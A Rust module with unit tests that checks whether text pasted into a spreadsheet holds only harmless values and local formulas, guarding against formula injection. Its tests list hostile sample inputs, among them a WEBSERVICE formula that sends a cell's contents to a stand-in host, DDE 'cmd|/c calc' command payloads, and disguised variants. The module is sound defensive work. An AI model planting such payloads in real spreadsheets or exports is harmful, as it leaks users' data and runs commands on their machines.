//! What a table would calculate from a text. A formula can fetch a page, and so send away what stands in the cells beside it.

/// Functions that only look at what they are given.
const KNOWN: &[&str] = &[
    "SUM", "AVERAGE", "MIN", "MAX", "COUNT", "COUNTA", "COUNTIF", "COUNTIFS", "SUMIF", "SUMIFS", "IF", "IFERROR", "AND", "OR", "NOT", "ROUND", "ROUNDUP", "ROUNDDOWN", "ABS", "TODAY", "NOW", "LEN", "LEFT", "RIGHT", "MID", "TRIM", "UPPER", "LOWER", "CONCAT", "VLOOKUP", "XLOOKUP", "INDEX", "MATCH",
];

/// Whether every cell of it is text, a number, or a formula that reaches nothing outside of its table. Looked at both as it
/// stands and as a table takes it apart when it is pasted.
pub fn stays(text: &str) -> bool {
    // A table that was told so once parts what is pasted at these signs too.
    let parted = |c: &str| c.split([',', ';', '|']).skip(1).map(|p| p.trim_matches(|c: char| c == '"' || c.is_whitespace())).filter(|p| p.starts_with('=')).all(formula);
    raw(text).all(|c| cell(c) && parted(c)) && pasted(text).iter().all(|c| cell(c))
}
fn raw(text: &str) -> impl Iterator<Item = &str> {
    text.split(|c: char| c.is_control() || matches!(c, '\u{2028}' | '\u{2029}'))
}
/// The cells of a text that is pasted: parted by tabs and lines, and one that begins with a quotation mark goes on to the next
/// single one, with whatever is in it.
fn pasted(text: &str) -> Vec<String> {
    let mut out = vec![];
    let mut c = text.chars().peekable();
    loop {
        let mut cell = String::new();
        while let Some(x) = c.next_if(|x| *x == ' ' || *x == '\u{feff}') {
            cell.push(x);
        }
        if c.next_if_eq(&'"').is_some() {
            while let Some(x) = c.next() {
                if x == '"' && c.next_if_eq(&'"').is_none() {
                    break;
                }
                cell.push(x);
            }
        }
        while let Some(x) = c.next_if(|x| !x.is_control() && !matches!(x, '\u{2028}' | '\u{2029}')) {
            cell.push(x);
        }
        out.push(cell);
        if c.next().is_none() {
            return out;
        }
    }
}
/// A piece that is put behind something else, which may not be seen while it is written.
pub fn piece(text: &str) -> bool {
    stays(text) && !text.contains(['(', '|', '!', '[', '{']) && !text.to_lowercase().contains("http")
}
/// Whether each cell of it is harmless as such a piece. One that begins like a formula is judged as one, and only that one.
pub fn pieces(text: &str) -> bool {
    let good = |c: &str| begins(c) && stays(c) || piece(c);
    raw(text).all(good) && pasted(text).iter().all(|c| good(c))
}
fn bare(text: &str) -> &str {
    text.trim_matches(|c: char| c.is_whitespace() || c.is_control() || c == '\u{feff}' || c == '\u{200b}')
}
fn begins(text: &str) -> bool {
    bare(text).starts_with(['=', '+', '-', '@', '\u{ff1d}', '\u{ff0b}', '\u{ff0d}', '\u{ff20}', '\u{2212}'])
}
fn cell(text: &str) -> bool {
    let t = bare(text);
    if !begins(t) {
        return true;
    }
    // "+49 123", "-5", "-12.50%".
    let number = |c: char| c.is_ascii_digit() || matches!(c, ' ' | '\u{a0}' | '.' | ',' | '%' | '-' | '/' | '(' | ')');
    if t.starts_with(['+', '-']) && t.len() > 1 && t[1..].chars().all(number) {
        return true;
    }
    formula(t)
}
fn formula(t: &str) -> bool {
    let c: Vec<char> = t.chars().collect();
    let mut i = 0;
    while i < c.len() {
        match c[i] {
            '"' => {
                let Some(n) = c[i + 1..].iter().position(|c| *c == '"') else { return false };
                let inside: String = c[i + 1..i + 1 + n].iter().collect::<String>().to_lowercase();
                if inside.contains("http") || inside.contains("://") || inside.contains("\\\\") || inside.contains('|') {
                    return false;
                }
                i += n + 2;
            }
            ' ' | '+' | '-' | '*' | '/' | '^' | '&' | '=' | '<' | '>' | ',' | ';' | ':' | '(' | ')' | '%' | '.' | '0'..='9' => i += 1,
            '$' | 'A'..='Z' | 'a'..='z' => {
                let from = i;
                while i < c.len() && (c[i].is_alphanumeric() || matches!(c[i], '$' | '_' | '.' | '\\')) {
                    i += 1;
                }
                let word: String = c[from..i].iter().collect::<String>().to_ascii_uppercase();
                let next = c[i..].iter().find(|c| **c != ' ');
                let before = c[..from].iter().rev().find(|c| **c != ' ');
                let good = if next == Some(&'(') { KNOWN.contains(&word.as_str()) } else { place(&word, next == Some(&':') || before == Some(&':')) || ["TRUE", "FALSE"].contains(&word.as_str()) };
                if !good {
                    return false;
                }
            }
            // Other tables, other files, other programs, names that somebody has given to anything.
            _ => return false,
        }
    }
    true
}
/// `B2`, `$B$2`, and in a range a whole column.
fn place(word: &str, range: bool) -> bool {
    let w = word.strip_prefix('$').unwrap_or(word);
    let letters = w.chars().take_while(char::is_ascii_uppercase).count();
    let rest = &w[letters..];
    let rest = rest.strip_prefix('$').unwrap_or(rest);
    let row = !rest.is_empty() && rest.len() <= 7 && rest.bytes().all(|b| b.is_ascii_digit());
    (1..=3).contains(&letters) && (row || range && w.len() == letters) || range && letters == 0 && row
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn formulas_that_stay_in_their_table() {
        for t in [
            "=SUM(A1:A3)", "=sum(a1:a3)", " =SUM(A1:A3)", "=A1+B2*3", "=$A$1", "=SUM(A:A)", "=SUM(1:3)", "=IF(A1>5,\"yes\",\"no\")", "=IFERROR(VLOOKUP(A2,D:E,2,FALSE),0)", "=ROUND(AVERAGE(B2:B9),2)", "=1+2", "-5", "+49 123", "+20 (100) 123-4567", "-12.50%", "milk", "", "5", "'=WEBSERVICE(\"x\")", "a=b", "12-3",
            "a\tb\n5", "+A1",
        ] {
            assert!(stays(t), "{t}");
        }
    }
    #[test]
    fn formulas_that_reach_outside() {
        for t in [
            "=WEBSERVICE(\"http://e.com/\"&A1)", "=webservice(A1)", "=sum(a1)+WEBSERVICE(A1)", "=SUM(A1)+WEBSERVICE (A1)", "=IMAGE(A1)", "=IMPORTXML(A1,A2)", "=IMPORTDATA(A1)", "=IMPORTHTML(A1)", "=IMPORTRANGE(A1)", "=IMPORTFEED(A1)", "=HYPERLINK(A1)", "=CALL(A1)", "=REGISTER.ID(A1)", "=_xlfn.WEBSERVICE(A1)",
            "=cmd|'/c calc'!A0", "+cmd|'/c calc'!A0", "-cmd|'/c calc'!A0", "@SUM(A1)", "=[book.xlsx]S!A1", "='C:\\[b.xlsx]S'!A1", "=S!A1", "=\"http://e.com\"", "\t =WEBSERVICE(A1)", "\u{a0}=WEBSERVICE(A1)", "\u{ff1d}WEBSERVICE(A1)", "=SUM(A1,\"x)", "=WEB", "=name", "-2+3+cmd|' /c calc'!A0", "=INDIRECT(A1)", "=A1#", "={1}",
        ] {
            assert!(!stays(t), "{t}");
        }
    }
    #[test]
    fn every_cell_of_what_is_pasted() {
        assert!(stays("1\t2\n=SUM(A1:B1)\tx"));
        for t in ["1\t2\n3\t=WEBSERVICE(A1)", "a\r=WEBSERVICE(A1)", "a\r\nb\u{2028}=WEBSERVICE(A1)"] {
            assert!(!stays(t), "{t:?}");
        }
    }
    #[test]
    fn a_piece_of_something_else() {
        assert!(piece("and more") && piece("5"));
        for t in ["SERVICE(\"x\")", "(", "|x", "!A0", "=WEB", "https"] {
            assert!(!piece(t), "{t}");
        }
    }
}
